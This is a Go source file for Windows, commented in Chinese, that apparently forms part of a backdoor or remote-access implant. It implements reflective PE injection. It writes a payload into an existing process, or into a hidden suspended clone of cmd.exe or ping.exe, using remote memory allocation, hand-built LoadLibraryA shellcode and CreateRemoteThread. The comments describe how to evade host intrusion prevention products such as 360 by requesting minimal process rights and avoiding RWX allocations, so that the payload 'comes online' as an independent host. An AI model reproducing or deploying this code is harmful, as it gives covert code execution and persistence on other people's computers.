//go:build windows

package main

// 反射 PE 加载器（Windows x64）：把一份 windows/amd64 PE 映像映射进目标进程并
// 从入口点起线程执行。用于进程注入（0xB4，已有 PID）与进程克隆（0xA3，新建挂起
// 进程）。与 donut 的 RunPE 不同，这里不复用 NtCreateSection + PAGE_EXECUTE_WRITECOPY
// 的映射技巧，而是 VirtualAllocEx + WriteProcessMemory 直接落映像——在
// Windows 7（含 RTM）上可用。
//
// 依赖前提：目标进程的 kernel32 已加载（Windows 进程恒成立）；载荷的导入表只
// 允许 kernel32（Go 后门的实际形态）——其它 DLL 会走远程 LoadLibraryA 兜底。

import (
	"bytes"
	"debug/pe"
	"encoding/binary"
	"errors"
	"fmt"
	"syscall"
	"unsafe"
)

const (
	reflMemCommit  = 0x1000
	reflMemReserve = 0x2000
	reflMemRelease = 0x8000
	reflPageRWX    = 0x40
	th32csSnapMod  = 0x00000008
	th32csSnapMod3 = 0x00000010
	// 最小权限集：PROCESS_ALL_ACCESS 是 HIPS（360 等）拦截远程注入的高危特征，
	// 注入只需要 查询/读/写/远程线程 四类权限。
	reflProcessAll = 0x0002 | 0x0400 | 0x0008 | 0x0020 | 0x0010
	maxDLLName     = 256
)

var (
	reflKernel32 = syscall.NewLazyDLL("kernel32.dll")

	reflOpenProcess       = reflKernel32.NewProc("OpenProcess")
	reflVirtualAllocEx    = reflKernel32.NewProc("VirtualAllocEx")
	reflVirtualFreeEx     = reflKernel32.NewProc("VirtualFreeEx")
	reflWriteProcessMem   = reflKernel32.NewProc("WriteProcessMemory")
	reflReadProcessMem    = reflKernel32.NewProc("ReadProcessMemory")
	reflCreateRemoteThred = reflKernel32.NewProc("CreateRemoteThread")
	reflWaitForSingle     = reflKernel32.NewProc("WaitForSingleObject")
	reflGetExitCodeThread = reflKernel32.NewProc("GetExitCodeThread")
	reflCloseHandle       = reflKernel32.NewProc("CloseHandle")
	reflGetModuleHandle   = reflKernel32.NewProc("GetModuleHandleA")
	reflLoadLibraryA      = reflKernel32.NewProc("LoadLibraryA")
	reflGetProcAddress    = reflKernel32.NewProc("GetProcAddress")
	reflTerminateThread   = reflKernel32.NewProc("TerminateThread")
	reflGetLastError      = reflKernel32.NewProc("GetLastError")
)

var (
	reflPsapi = syscall.NewLazyDLL("psapi.dll")

	reflEnumProcessModules = reflPsapi.NewProc("EnumProcessModules")
	reflGetModuleBaseNameW = reflPsapi.NewProc("GetModuleBaseNameW")
)

// peImage 是一份已解析的 PE32+ 映像。
type peImage struct {
	raw          []byte
	sizeOfImage  uint32
	sizeOfHdrs   uint32
	imageBase    uint64
	entryRVA     uint32
	sections     []*pe.Section
	importRVA    uint32
	importSize   uint32
	baseRelocRVA uint32
	baseRelocSz  uint32
}

// parsePE 解析 PE32+（windows/amd64）映像。
func parsePE(data []byte) (*peImage, error) {
	f, err := pe.NewFile(bytes.NewReader(data))
	if err != nil {
		return nil, fmt.Errorf("解析 PE 失败：%w", err)
	}
	defer f.Close()
	opt, ok := f.OptionalHeader.(*pe.OptionalHeader64)
	if !ok {
		return nil, errors.New("只支持 PE32+（windows/amd64）载荷")
	}
	img := &peImage{
		raw:         data,
		sizeOfImage: opt.SizeOfImage,
		sizeOfHdrs:  opt.SizeOfHeaders,
		imageBase:   opt.ImageBase,
		entryRVA:    opt.AddressOfEntryPoint,
		sections:    make([]*pe.Section, 0, len(f.Sections)),
	}
	for _, s := range f.Sections {
		img.sections = append(img.sections, s)
	}
	if len(opt.DataDirectory) > 1 {
		img.importRVA = opt.DataDirectory[1].VirtualAddress
		img.importSize = opt.DataDirectory[1].Size
	}
	if len(opt.DataDirectory) > 5 {
		img.baseRelocRVA = opt.DataDirectory[5].VirtualAddress
		img.baseRelocSz = opt.DataDirectory[5].Size
	}
	return img, nil
}

// buildRemoteImage 在本地构造最终的远端映像（头 + 节 + 重定位 + 导入表修复）。
// remoteBase 是远端分配到的基址；dllBase 回调返回某 DLL 在目标进程中的基址
// （未加载时先远程 LoadLibrary 再返回）。
func (img *peImage) buildRemoteImage(pid uint32, remoteBase uint64, dllBase func(string) (uint64, error)) ([]byte, error) {
	image := make([]byte, img.sizeOfImage)
	// 头
	hdr := img.sizeOfHdrs
	if hdr > uint32(len(img.raw)) {
		hdr = uint32(len(img.raw))
	}
	copy(image, img.raw[:hdr])
	// 节
	for _, s := range img.sections {
		if s.Size == 0 || s.Offset == 0 {
			continue
		}
		src := img.raw[s.Offset:]
		if uint32(len(src)) > s.Size {
			src = src[:s.Size]
		}
		dst := s.VirtualAddress
		if dst >= uint32(len(image)) {
			continue
		}
		end := dst + uint32(len(src))
		if end > uint32(len(image)) {
			src = src[:uint32(len(image))-dst]
			end = dst + uint32(len(src))
		}
		copy(image[dst:end], src)
	}
	// 基址重定位（DIR64）
	delta := int64(remoteBase) - int64(img.imageBase)
	if img.baseRelocRVA != 0 && img.baseRelocSz != 0 && delta != 0 {
		pos := uint32(0)
		for pos < img.baseRelocSz {
			rva := img.baseRelocRVA + pos
			if rva+8 > uint32(len(image)) {
				return nil, errors.New("重定位表越界")
			}
			blockVA := binary.LittleEndian.Uint32(image[rva:])
			blockSize := binary.LittleEndian.Uint32(image[rva+4:])
			if blockSize < 8 {
				break
			}
			for off := uint32(8); off+2 <= blockSize; off += 2 {
				entryVA := img.baseRelocRVA + pos + off
				if entryVA+2 > uint32(len(image)) {
					break
				}
				entry := binary.LittleEndian.Uint16(image[entryVA:])
				typ := entry >> 12
				ofs := uint32(entry & 0x0FFF)
				if typ == 0 { // IMAGE_REL_BASED_ABSOLUTE
					continue
				}
				if typ != 10 { // IMAGE_REL_BASED_DIR64
					return nil, fmt.Errorf("不支持的重定位类型：%d", typ)
				}
				target := blockVA + ofs
				if target+8 > uint32(len(image)) {
					continue
				}
				value := binary.LittleEndian.Uint64(image[target:])
				binary.LittleEndian.PutUint64(image[target:], uint64(int64(value)+delta))
			}
			pos += blockSize
		}
	}
	// 导入表修复
	if img.importRVA != 0 {
		if err := img.fixImports(image, dllBase); err != nil {
			return nil, err
		}
	}
	return image, nil
}

// fixImports 把导入表里的函数地址替换成目标进程内的真实地址。
func (img *peImage) fixImports(image []byte, dllBase func(string) (uint64, error)) error {
	pos := img.importRVA
	for {
		if pos+20 > uint32(len(image)) {
			return errors.New("导入表越界")
		}
		desc := image[pos : pos+20]
		oft := binary.LittleEndian.Uint32(desc[0:])
		nameRVA := binary.LittleEndian.Uint32(desc[12:])
		firstThunk := binary.LittleEndian.Uint32(desc[16:])
		if oft == 0 && nameRVA == 0 && firstThunk == 0 {
			return nil
		}
		dllName, err := cStringAt(image, nameRVA)
		if err != nil {
			return err
		}
		remoteDLL, err := dllBase(dllName)
		if err != nil {
			return err
		}
		thunk := oft
		if thunk == 0 {
			thunk = firstThunk
		}
		for i := uint32(0); ; i++ {
			tpos := thunk + i*8
			if tpos+8 > uint32(len(image)) {
				return errors.New("导入 thunk 越界")
			}
			val := binary.LittleEndian.Uint64(image[tpos:])
			if val == 0 {
				break
			}
			procName := ""
			ordinal := uint16(0)
			if val&(1<<63) != 0 {
				ordinal = uint16(val & 0xFFFF)
			} else {
				procName, err = cStringAt(image, uint32(val)+2)
				if err != nil {
					return err
				}
			}
			localDLL, err := localModuleBase(dllName)
			if err != nil {
				return err
			}
			localProc, err := localProcAddr(dllName, procName, ordinal)
			if err != nil {
				return fmt.Errorf("解析 %s!%s 失败：%w", dllName, procName, err)
			}
			remoteProc := remoteDLL + (localProc - localDLL)
			iATPos := firstThunk + i*8
			if iATPos+8 > uint32(len(image)) {
				return errors.New("IAT 越界")
			}
			binary.LittleEndian.PutUint64(image[iATPos:], remoteProc)
		}
		pos += 20
	}
}

// cStringAt 读映像内以 0 结尾的字符串。
func cStringAt(image []byte, rva uint32) (string, error) {
	if rva >= uint32(len(image)) {
		return "", errors.New("字符串 RVA 越界")
	}
	end := rva
	for end < uint32(len(image)) && image[end] != 0 {
		end++
	}
	if end == uint32(len(image)) {
		return "", errors.New("字符串未终止")
	}
	return string(image[rva:end]), nil
}

// localModuleBase 返回某 DLL 在本进程中的基址。
func localModuleBase(dllName string) (uint64, error) {
	name := dllName
	if len(name) == 0 {
		return 0, errors.New("DLL 名为空")
	}
	h := syscall.NewLazyDLL(name).Handle()
	return uint64(h), nil
}

// localProcAddr 返回某导入函数在本进程中的地址。
func localProcAddr(dllName, procName string, ordinal uint16) (uint64, error) {
	dll := syscall.NewLazyDLL(dllName)
	name := procName
	if ordinal != 0 {
		name = fmt.Sprintf("#%d", ordinal)
	}
	proc := dll.NewProc(name)
	return uint64(proc.Addr()), nil
}

// remoteModuleBase 在目标进程中按 DLL 基名查找模块基址（不存在返回 0）。
// 用 psapi 的 EnumProcessModules + GetModuleBaseNameW：Windows 7 可用，且不需要
// 自己定义 Toolhelp 模块快照结构。
func remoteModuleBase(pid uint32, dllName string) uint64 {
	proc, err := winOpenProcess(pid, reflProcessAll)
	if err != nil {
		return 0
	}
	defer syscall.CloseHandle(proc)
	want := baseName(dllName)
	const maxModules = 512
	mods := make([]uintptr, maxModules)
	var needed uintptr
	ok, _, _ := reflEnumProcessModules.Call(uintptr(proc), uintptr(unsafe.Pointer(&mods[0])), uintptr(len(mods)*8), uintptr(unsafe.Pointer(&needed)))
	if ok == 0 {
		return 0
	}
	n := int(needed / 8)
	if n > len(mods) {
		n = len(mods)
	}
	buf := make([]uint16, 260)
	for i := 0; i < n; i++ {
		if mods[i] == 0 {
			continue
		}
		copied, _, _ := reflGetModuleBaseNameW.Call(uintptr(proc), mods[i], uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)))
		if copied == 0 {
			continue
		}
		got := syscall.UTF16ToString(buf[:copied])
		if equalBaseName(got, want) {
			return uint64(mods[i])
		}
	}
	return 0
}

// baseName 取路径/名字的基名并转小写。
func baseName(path string) string {
	out := make([]byte, 0, len(path))
	for i := len(path) - 1; i >= 0; i-- {
		if path[i] == '\\' || path[i] == '/' {
			break
		}
		c := path[i]
		if c >= 'A' && c <= 'Z' {
			c += 'a' - 'A'
		}
		out = append(out, c)
	}
	for i, j := 0, len(out)-1; i < j; i, j = i+1, j-1 {
		out[i], out[j] = out[j], out[i]
	}
	return string(out)
}

// equalBaseName 比较两个 DLL 基名（大小写不敏感，忽略路径）。
func equalBaseName(a, b string) bool {
	if b == "" {
		return false
	}
	an, bn := baseName(a), baseName(b)
	if an == bn {
		return true
	}
	// 兼容 api-ms-win-* 与带 .dll 后缀差异
	return trimDLL(an) == trimDLL(bn)
}

// trimDLL 去掉 .dll 后缀。
func trimDLL(name string) string {
	if len(name) > 4 && name[len(name)-4:] == ".dll" {
		return name[:len(name)-4]
	}
	return name
}

// stubLoadLibrary 生成一段 x64 机器码：调用 LoadLibraryA(name)，把返回值写回 out。
func stubLoadLibrary(llAddr, namePtr, outPtr uint64) []byte {
	code := []byte{
		0x48, 0x83, 0xEC, 0x28, // sub rsp, 0x28
		0x48, 0xB8, // mov rax, imm64
	}
	code = appendU64(code, llAddr)
	code = append(code, 0x48, 0xB9) // mov rcx, imm64
	code = appendU64(code, namePtr)
	code = append(code, 0xFF, 0xD0) // call rax
	code = append(code, 0x48, 0xB9) // mov rcx, imm64
	code = appendU64(code, outPtr)
	code = append(code, 0x48, 0x89, 0x01)       // mov [rcx], rax
	code = append(code, 0x48, 0x83, 0xC4, 0x28) // add rsp, 0x28
	code = append(code, 0xC3)                   // ret
	return code
}

// appendU64 追加小端 64 位整数。
func appendU64(dst []byte, v uint64) []byte {
	var b [8]byte
	binary.LittleEndian.PutUint64(b[:], v)
	return append(dst, b[:]...)
}

// remoteLoadLibrary 在目标进程内调用 LoadLibraryA 加载 DLL，返回模块基址。
func remoteLoadLibrary(pid uint32, dllName string, procHandle syscall.Handle) (uint64, error) {
	name := []byte(dllName)
	name = append(name, 0)
	// 目标进程 kernel32!LoadLibraryA 地址
	k32Remote := remoteModuleBase(pid, "kernel32.dll")
	if k32Remote == 0 {
		return 0, errors.New("目标进程缺少 kernel32")
	}
	localK32, err := localModuleBase("kernel32.dll")
	if err != nil {
		return 0, err
	}
	localLL := reflKernel32.NewProc("LoadLibraryA")
	remoteLL := k32Remote + (uint64(localLL.Addr()) - localK32)

	const scratchSize = 0x1000
	mem, err := winAllocRemote(procHandle, scratchSize, injPageReadWrite)
	if err != nil {
		return 0, fmt.Errorf("远程分配失败：%v", err)
	}
	defer winFreeRemote(procHandle, mem, scratchSize)
	namePtr := uint64(mem)
	outPtr := namePtr + 0x400
	codePtr := namePtr + 0x480
	if err := winWriteRemote(procHandle, uintptr(namePtr), name); err != nil {
		return 0, fmt.Errorf("写入 DLL 名失败：%v", err)
	}
	code := stubLoadLibrary(remoteLL, namePtr, outPtr)
	if err := winWriteRemote(procHandle, uintptr(codePtr), code); err != nil {
		return 0, fmt.Errorf("写入 LoadLibrary stub 失败：%v", err)
	}
	if _, err := winProtectRemote(procHandle, uintptr(codePtr), uintptr(len(code)), injPageExecuteRead); err != nil {
		return 0, fmt.Errorf("设置 stub 执行权限失败：%v", err)
	}
	winFlushInstructionCache(procHandle)
	th, err := winCreateRemoteThread(procHandle, uintptr(codePtr))
	if err != nil {
		return 0, fmt.Errorf("远程线程创建失败：%v", err)
	}
	defer syscall.CloseHandle(th)
	winWaitThread(th, 10000)
	var out [8]byte
	if err := winReadRemote(procHandle, uintptr(outPtr), out[:]); err != nil {
		return 0, fmt.Errorf("读取 LoadLibrary 结果失败：%v", err)
	}
	base := binary.LittleEndian.Uint64(out[:])
	if base == 0 {
		return 0, fmt.Errorf("远程 LoadLibrary 失败：%s", dllName)
	}
	return base, nil
}

// injectPE 把 PE 映像反射加载进指定进程。
//
// allowLocalDLLFallback 为 true 时（克隆场景：目标刚创建、加载器可能还没登记
// 模块表），目标进程里查不到某个系统 DLL 时回落到**本进程**的 DLL 基址——
// Windows 7 的系统 DLL（kernel32 等）是每次开机随机一次、所有进程共享同一基址，
// 因此这份回落是可靠的；普通注入（已有进程）不使用这条回落，避免猜测。
//
// 返回 err 表示装载/线程创建失败；返回 nil 但 threadAlive=false 表示载荷线程已退出
// （载荷自身崩溃或入口返回），调用方据此判定注入是否真的成功。
func injectPE(pid uint32, peData []byte, allowLocalDLLFallback bool) (threadAlive bool, err error) {
	if pid == 0 {
		return false, errors.New("目标 PID 非法")
	}
	img, err := parsePE(peData)
	if err != nil {
		return false, err
	}
	proc, err := winOpenProcess(pid, reflProcessAll)
	if err != nil {
		return false, fmt.Errorf("打开目标进程失败：%v", err)
	}
	defer syscall.CloseHandle(proc)

	// 先以 RW 写入，再按节改成最终保护：远程 RWX 分配是 HIPS 的强特征。
	mem, err := winAllocRemote(proc, uintptr(img.sizeOfImage), injPageReadWrite)
	if err != nil {
		return false, fmt.Errorf("远程映像分配失败：%v", err)
	}
	remoteBase := uint64(mem)

	cache := map[string]uint64{}
	dllBase := func(name string) (uint64, error) {
		if b, ok := cache[name]; ok {
			return b, nil
		}
		if b := remoteModuleBase(pid, name); b != 0 {
			cache[name] = b
			return b, nil
		}
		if allowLocalDLLFallback {
			if b, lerr := localModuleBase(name); lerr == nil && b != 0 {
				cache[name] = b
				return b, nil
			}
		}
		b, err := remoteLoadLibrary(pid, name, proc)
		if err != nil {
			return 0, err
		}
		cache[name] = b
		return b, nil
	}
	imageBytes, err := img.buildRemoteImage(pid, remoteBase, dllBase)
	if err != nil {
		return false, err
	}
	if err := winWriteRemote(proc, mem, imageBytes); err != nil {
		return false, fmt.Errorf("写入远端映像失败：%v", err)
	}
	// 按节恢复保护：可执行节 RX、可写节 RW、其余 R；PE 头页只读。
	if err := protectRemoteImage(proc, remoteBase, img); err != nil {
		return false, fmt.Errorf("设置远端映像保护失败：%v", err)
	}
	winFlushInstructionCache(proc)
	entry := remoteBase + uint64(img.entryRVA)
	th, err := winCreateRemoteThread(proc, uintptr(entry))
	if err != nil {
		return false, fmt.Errorf("创建入口线程失败：%v", err)
	}
	defer syscall.CloseHandle(th)
	// 等 2 秒：线程仍在跑说明载荷已接管；立即退出说明载荷崩溃/入口返回。
	if !winWaitThread(th, 2000) { // 超时 = 线程还活着
		return true, nil
	}
	return false, fmt.Errorf("注入线程已退出（exit=0x%X），载荷未能存活", winThreadExitCode(th))
}

// protectRemoteImage 按 PE 节的 Characteristics 设置远端映像页保护。
func protectRemoteImage(proc syscall.Handle, remoteBase uint64, img *peImage) error {
	const (
		imageScnMemExecute = 0x20000000
		imageScnMemWrite   = 0x80000000
	)
	if img.sizeOfHdrs > 0 {
		if _, err := winProtectRemote(proc, uintptr(remoteBase), uintptr(img.sizeOfHdrs), injPageReadOnly); err != nil {
			return err
		}
	}
	for _, s := range img.sections {
		if s.Size == 0 || s.VirtualAddress == 0 {
			continue
		}
		prot := uint32(injPageReadOnly)
		switch {
		case s.Characteristics&imageScnMemExecute != 0:
			prot = injPageExecuteRead
		case s.Characteristics&imageScnMemWrite != 0:
			prot = injPageReadWrite
		}
		if _, err := winProtectRemote(proc, uintptr(remoteBase)+uintptr(s.VirtualAddress), uintptr(s.Size), prot); err != nil {
			return err
		}
	}
	return nil
}

// createSuspendedProcess 以指定映像路径创建一个挂起的新进程（隐藏窗口）。
func createSuspendedProcess(imagePath string) (procHandle uintptr, threadHandle uintptr, err error) {
	const (
		createSuspended = 0x00000004
		createNoWindow  = 0x08000000
		startfUseShow   = 0x00000001
		swHide          = 0
	)
	var si syscall.StartupInfo
	var pi syscall.ProcessInformation
	si.Cb = uint32(unsafe.Sizeof(si))
	si.Flags = startfUseShow
	si.ShowWindow = swHide
	pathPtr, err := syscall.UTF16PtrFromString(imagePath)
	if err != nil {
		return 0, 0, err
	}
	procCreateProcessW := reflKernel32.NewProc("CreateProcessW")
	ok, _, callErr := procCreateProcessW.Call(0, uintptr(unsafe.Pointer(pathPtr)), 0, 0, 0,
		createSuspended|createNoWindow, 0, 0, uintptr(unsafe.Pointer(&si)), uintptr(unsafe.Pointer(&pi)))
	if ok == 0 {
		return 0, 0, fmt.Errorf("创建挂起进程失败：%v", callErr)
	}
	return uintptr(pi.Process), uintptr(pi.Thread), nil
}

// currentProcessID 返回当前进程 PID。
func currentProcessID() uint32 { return uint32(syscall.Getpid()) }

// isPEPayload 判断载荷是否为 PE 映像（反射加载格式）：注入链路的产物是
// windows/amd64 可执行文件的 hex 文本，解码后以 "MZ" 开头；旧版监听器生成的
// donut shellcode 不是 PE，走兼容路径。
func isPEPayload(data []byte) bool {
	return len(data) >= 2 && data[0] == 'M' && data[1] == 'Z'
}

// getProcessID 返回进程句柄对应的 PID。
func getProcessID(proc uintptr) uint32 {
	id, _, _ := reflKernel32.NewProc("GetProcessId").Call(proc)
	return uint32(id)
}

// injectPEPayload 把 PE 载荷反射加载进已有 PID 的进程（0xB4）。
func injectPEPayload(pid int, peData []byte) error {
	alive, err := injectPE(uint32(pid), peData, false)
	if err != nil {
		return err
	}
	if !alive {
		return errors.New("注入线程已退出，载荷未能存活")
	}
	return nil
}

// cloneAndInjectPE 以模板进程映像创建新进程，把 PE 载荷反射加载进去（0xA3）。
//
// 新进程以**挂起**方式创建（CREATE_SUSPENDED）：这样模板进程的主线程在注入完成
// 前不会执行（cmd.exe / ping.exe 这类无参启动会立刻退出），注入成功后终止该
// 挂起的主线程——载荷线程接管进程，进程存活并作为独立主机上线。
func cloneAndInjectPE(templatePID int, peData []byte) error {
	imagePath, err := templateImagePath(templatePID)
	if err != nil {
		// 取不到完整路径时回落到 Toolhelp 快照里的映像基名（与平台内置后门取舍一致）。
		name, nameErr := templateImageName(uint32(templatePID))
		if nameErr != nil {
			return fmt.Errorf("获取模板进程映像失败：%v", err)
		}
		imagePath = name
	}
	child, childThread, err := createSuspendedProcess(imagePath)
	if err != nil {
		return fmt.Errorf("创建克隆进程失败：%v", err)
	}
	defer reflCloseHandle.Call(child)
	if childThread != 0 {
		defer reflCloseHandle.Call(childThread)
	}
	childPID := getProcessID(child)
	if childPID == 0 {
		return errors.New("获取克隆进程 PID 失败")
	}
	// 挂起进程的模块表尚未初始化：按「同一次开机内系统 DLL 基址跨进程一致」
	// 回落本进程的 DLL 基址（仅克隆场景允许）。
	alive, err := injectPE(childPID, peData, true)
	if err != nil {
		_ = syscall.TerminateProcess(syscall.Handle(child), 1)
		return fmt.Errorf("向克隆进程注入失败：%v", err)
	}
	if !alive {
		_ = syscall.TerminateProcess(syscall.Handle(child), 1)
		return errors.New("克隆进程内的载荷线程已退出")
	}
	// 载荷线程已接管：挂起的模板主线程没有继续执行的必要，终止它（否则
	// 无参启动的模板主线程一恢复就会 ExitProcess）。
	if childThread != 0 {
		reflTerminateThread.Call(childThread, 0)
	}
	return nil
}
